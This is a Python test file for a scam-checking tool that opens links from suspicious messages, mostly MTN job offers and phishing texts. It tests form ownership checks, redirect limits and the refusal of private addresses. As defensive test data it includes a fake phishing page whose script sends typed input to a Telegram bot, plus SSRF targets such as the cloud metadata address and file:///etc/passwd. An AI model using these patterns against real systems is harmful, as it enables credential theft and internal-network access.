"""Opening a link for the reader: what it may reach, what the page is judged on, and who owns a form. Nothing leaves the machine."""
import base64
import socket
import uuid

import pytest

from checkam import agents, privacy
from checkam.adapters import linkcheck, linkopen

MTN, OTHER = "c9b9cb50-3644-4db4-a267-fa84df2f4ceb", "11111111-2222-3333-4444-555555555555"
AGES = {"forms.cloud.microsoft": 900, "docs.google.com": 9000, "bit.ly": 6000, "mtn.cm": 2700, "old-school.org": 4000}


HOME = {"mtn.cm": ("https://docs.google.com/forms/d/e/REAL/viewform", "https://api.whatsapp.com/send/?phone=237650528787&type=phone_number", "https://partner.example/a")}


def form(owner):
    ident = base64.urlsafe_b64encode(uuid.UUID(owner).bytes_le + bytes(range(40))).decode().rstrip("=")
    return f"https://forms.cloud.microsoft/Pages/ResponsePage.aspx?id={ident}&origin=QRCode"


def page(final, **k):
    return {"ok": True, "final": final, "hops": 0, "text": "", "password": False, "secret": False, "fields": 0, "app": False, **k}


@pytest.fixture
def web(monkeypatch):
    """A small pretend web: address -> the page it opens."""
    pages = {}
    monkeypatch.setenv("CHECKAM_OPEN_LINKS", "1")
    monkeypatch.setattr(linkcheck, "enabled", lambda: True)
    monkeypatch.setattr(linkcheck, "prefetch", lambda hosts: None)
    monkeypatch.setattr(linkcheck, "age_days", lambda host, budget=5.0: AGES.get(host))
    monkeypatch.setattr(linkopen, "prefetch", lambda urls: None)
    monkeypatch.setattr(linkopen, "visit", lambda url, trace=None, budget=7.0: pages.get(url))
    monkeypatch.setattr(linkopen, "organisation", lambda d: {"mtn.com": MTN, "mtn-group-jobs.com": MTN, "mtngroup.onmicrosoft.com": MTN, "other.onmicrosoft.com": OTHER}.get(d))
    monkeypatch.setattr(linkopen, "_home", lambda d: {linkopen._same(a) for a in HOME.get(d, ())})
    return pages


def check(text):
    return agents.run_check(text, persist=False, echo=False)


JOB = "MTN needs applicants for several roles. To apply, scan the QR Code or open {}"


def test_a_form_made_inside_the_company_it_speaks_for_is_not_called_a_scam(web):
    card = check(JOB.format(form(MTN)))
    assert card["verdict"] in ("looks_genuine", "cant_tell") and "own Microsoft account" in str(card["why"])


@pytest.mark.parametrize("link", [form(OTHER), form(linkopen.MS_PERSONAL), "https://docs.google.com/forms/d/e/1FAI/viewform"])
def test_the_same_words_with_a_form_nobody_can_tie_to_the_company_stay_a_warning(web, link):
    assert check(JOB.format(link))["verdict"] in ("suspicious", "scam")


@pytest.mark.parametrize("extra", [" Pay 5000 FCFA to 677123456 before.", " Send your PIN to 677123456.", " Also register on https://mtn-jobs.xyz"])
def test_a_genuine_form_does_not_excuse_what_else_the_message_asks(web, extra):
    assert check(JOB.format(form(MTN)) + extra)["verdict"] in ("suspicious", "scam")


@pytest.mark.parametrize("link", ["https://mtngroup.sharepoint.com/sites/jobs/apply.aspx", "https://mtn-group-jobs.com/apply",
                                  "https://docs.google.com/forms/d/e/REAL/viewform?usp=sf_link"])
def test_other_proofs_that_a_link_is_theirs(web, link):
    card = check(JOB.format(link))
    assert card["verdict"] in ("looks_genuine", "cant_tell"), card["why"]


@pytest.mark.parametrize("link", ["https://other.sharepoint.com/sites/jobs", "https://docs.google.com/forms/d/e/FAKE/viewform", "https://mtn-hiring.example/apply"])
def test_without_a_proof_the_same_words_stay_a_warning(web, link):
    assert check(JOB.format(link))["verdict"] in ("suspicious", "scam")


def test_a_proven_link_does_not_excuse_a_demand(web):
    assert check(JOB.format("https://mtn-group-jobs.com/apply") + " Pay 5000 FCFA to 677123456 before.")["verdict"] in ("suspicious", "scam")


def test_a_site_they_only_link_to_is_never_proof(web):
    out = agents._open_links(agents.Case("r", "", agents.intake(JOB.format("https://partner.example/b"), agents.Trace(echo=False))), agents.Trace(echo=False))
    assert [(x.direction, x.weight) for x in out if x.tool == "link_owner"] == [("context", "weak")]


def test_a_chat_their_site_publishes_is_known_by_its_number_only(web):
    assert linkopen.vouched("https://wa.me/237650528787?text=Bonjour", ("mtn.cm",), True) == "mtn.cm"
    assert linkopen.vouched("https://wa.me/237677000000", ("mtn.cm",), True) == ""


def test_the_bare_name_of_a_shared_site_is_never_vouched_for(web):
    assert linkopen.vouched("https://api.whatsapp.com", ("mtn.cm",), True) == ""
    assert linkopen.vouched("https://docs.google.com/forms/d/e/OTHER", ("mtn.cm",), True) == ""


def test_their_own_site_is_read_but_never_followed_elsewhere(monkeypatch):
    pages = {"https://a.cm/": (200, {}, b"<a href='/careers'>x</a><a href='https://forms.gle/q?utm_source=w'>f</a>"),
             "https://a.cm/careers": (302, {"location": "https://evil.example/"}, b"")}
    monkeypatch.setattr(linkopen, "_get", lambda url, left, most=0: pages[url])  # evil.example would raise
    assert linkopen._home_links("a.cm") == {"forms.gle/q"}


def test_a_page_that_sends_what_you_type_to_a_chat(web, monkeypatch):
    monkeypatch.setattr(linkopen, "_get", lambda url, left: (200, {}, b"<title>MTN MoMo</title><input name=phone><script>fetch('https://api.telegram.org/bot1:x/sendMessage')</script>"))
    web["https://aide-compte.example/x"] = linkopen._visit("https://aide-compte.example/x")
    card = check("Bonjour, voici la page https://aide-compte.example/x")
    assert card["verdict"] in ("suspicious", "scam") and "Telegram" in str(card["why"])


def test_a_short_link_is_judged_on_where_it_ends(web):
    web["https://bit.ly/a"] = page("https://mtn.cm/offres")
    web["https://bit.ly/b"] = page("https://mtn-cadeau.xyz/win")
    say = "MTN : choisissez votre nouveau forfait ici https://bit.ly/{}"
    good, bad = check(say.format("a")), check(say.format("b"))
    assert good["verdict"] not in ("scam", "suspicious") and bad["verdict"] in ("scam", "suspicious")
    assert "mtn-cadeau.xyz" in str(bad["why"])


@pytest.mark.parametrize("found", [{"secret": True}, {"app": True}, {"text": "Entrez votre code secret pour continuer. Donnez votre code PIN"}])
def test_what_the_page_asks_counts_even_when_the_message_asks_nothing(web, found):
    web["https://monsite-aide.com/x"] = page("https://monsite-aide.com/x", **found)
    assert check("Bonjour, regarde https://monsite-aide.com/x")["verdict"] in ("scam", "suspicious")


def test_a_login_page_on_a_site_that_has_existed_for_years_is_not_held_against_it(web):
    web["https://old-school.org/results"] = page("https://old-school.org/results", password=True, secret=True)
    assert check("Les résultats sont sur https://old-school.org/results")["verdict"] not in ("scam", "suspicious")


# ---------------------------------------------------------------- the visit itself
@pytest.mark.parametrize("ip", ["127.0.0.1", "10.0.0.5", "192.168.1.1", "169.254.169.254", "100.64.0.1", "0.0.0.0", "224.0.0.1"])
def test_a_private_address_is_never_reached_however_it_is_named(monkeypatch, ip):
    monkeypatch.setattr(socket, "getaddrinfo", lambda *a, **k: [(2, 1, 6, "", ("93.184.216.34", 0)), (2, 1, 6, "", (ip, 0))])
    monkeypatch.setattr(linkopen.httpx, "Client", lambda **k: pytest.fail("a connection was attempted"))
    assert linkopen._visit("https://innocent.example/")["ok"] is False


@pytest.mark.parametrize("url", ["ftp://a.com/x", "https://a.com:8443/", "https://user:pw@a.com/", "file:///etc/passwd"])
def test_odd_addresses_are_refused_before_any_lookup(monkeypatch, url):
    monkeypatch.setattr(socket, "getaddrinfo", lambda *a, **k: pytest.fail("looked up"))
    assert linkopen._visit(url)["ok"] is False


def test_every_redirect_is_checked_again_and_they_are_limited(monkeypatch):
    asked = []
    monkeypatch.setattr(linkopen, "_get", lambda url, left: asked.append(url) or (302, {"location": f"/{len(asked)}"}, b""))
    linkopen._visit("https://loop.example/")
    assert len(asked) == linkopen.HOPS + 1


def test_the_page_is_read_for_what_it_asks_and_its_scripts_are_ignored(monkeypatch):
    body = b"<title>t</title><script>code secret</script><p>Bonjour</p><input type=hidden name=pin><input type=password name=a><input name='code_secret'>"
    monkeypatch.setattr(linkopen, "_get", lambda url, left: (200, {}, body))
    p = linkopen._visit("https://x.example/")
    assert p["ok"] and p["password"] and p["secret"] and p["fields"] == 2 and p["text"] == "Bonjour"


@pytest.mark.parametrize("url", ["https://x.com/unsubscribe?u=1", "https://x.com/reset?token=abc", "https://x.com/confirm/0123456789abcdef0123"])
def test_an_address_that_would_act_for_the_reader_is_not_opened(monkeypatch, url):
    monkeypatch.setenv("CHECKAM_OPEN_LINKS", "1")
    monkeypatch.setattr(linkopen, "_visit", lambda u: pytest.fail("opened"))
    assert linkopen.visit(url) is None


# ---------------------------------------------------------------- endings and names
def test_only_endings_that_check_who_registers_count_as_closed():
    assert all(linkcheck.closed(h) for h in ("minesup.gov.cm", "www.gov.uk", "state.gov", "ox.ac.uk", "who.int"))
    assert not any(linkcheck.closed(h) for h in ("mtn.cm", "bourse.cm", "minesup-gov.cm", "gov.cm.example.com", "mygov.com", "a.org"))


def test_a_name_inside_the_address_alone_is_not_a_claim():
    f = agents.intake("https://aide-mtn.example.com/x", agents.Trace(echo=False))
    assert agents._claim(agents.Case("r", "", f)) is None
    f = agents.intake("MTN : https://aide.example.com/x", agents.Trace(echo=False))
    assert agents._claim(agents.Case("r", "", f))[0] == "MTN"


def test_the_full_address_is_kept_out_of_the_facts():
    a = form(MTN)
    assert list(privacy.addresses("Apply: " + a)) == ["forms.cloud.microsoft"]
    assert a not in str(privacy.extract("Apply: " + a)["links"])


def test_a_neighbour_at_the_same_hosting_company_is_not_vouched_for(monkeypatch):
    """MTN's jobs are on an Oracle address. Anybody can rent the next one."""
    monkeypatch.setattr(linkopen, "_home", lambda d: {"ehle.fa.em2.oraclecloud.com/hcmUI/jobs", "orange.com"})
    monkeypatch.setattr(linkopen, "enabled", lambda: True)
    assert linkopen.vouched("https://ehle.fa.em2.oraclecloud.com/other", ("mtn.cm",), False) == "mtn.cm"
    assert linkopen.vouched("https://careers.orange.com/x", ("mtn.cm",), False) == "mtn.cm"
    assert linkopen.vouched("https://evil.oraclecloud.com/hcmUI/jobs", ("mtn.cm",), False) == ""


def test_a_site_that_does_not_answer_is_known_from_its_last_reading(monkeypatch):
    def never(d):
        raise AssertionError("the site itself is not needed")
    monkeypatch.setattr(linkopen, "_home", never)
    monkeypatch.setattr(linkopen, "enabled", lambda: True)
    assert linkopen.vouched("https://wa.me/237650528787", ("mtn.cm",), True) == "mtn.cm"
    assert linkopen.vouched("https://www.facebook.com/afrilandfirstbank", ("afrilandfirstbank.com",), True) == "afrilandfirstbank.com"
    for domain, was in linkopen._official().items():
        assert was["read"] in ("program", "browser") and was["on"] >= "2026-12-13" and was["links"], domain
        assert all(x == linkopen._same("https://" + x) for x in was["links"]), domain


def test_a_site_that_only_answers_with_www_is_read(monkeypatch):
    asked = []

    def get(url, left, most=0):
        asked.append(url)
        if "://www." not in url:
            raise OSError("the certificate is for www")
        return 200, {}, b'<a href="https://www.facebook.com/OrangeCameroun">x</a>'
    monkeypatch.setattr(linkopen, "_get", get)
    assert linkopen._home_links("orange.cm") == {"facebook.com/OrangeCameroun"} and asked == ["https://orange.cm/", "https://www.orange.cm/"]


def test_a_page_on_a_site_anyone_can_use_is_not_excused_by_the_age_of_that_site(web, monkeypatch):
    # sharepoint.com and docs.google.com are decades old; the page on them was made by whoever made it
    monkeypatch.setattr(linkcheck, "age_days", lambda host, budget=5.0: 7000)
    for link in ("https://other.sharepoint.com/sites/jobs", "https://docs.google.com/forms/d/e/FAKE/viewform"):
        assert check(JOB.format(link))["verdict"] in ("suspicious", "scam"), link
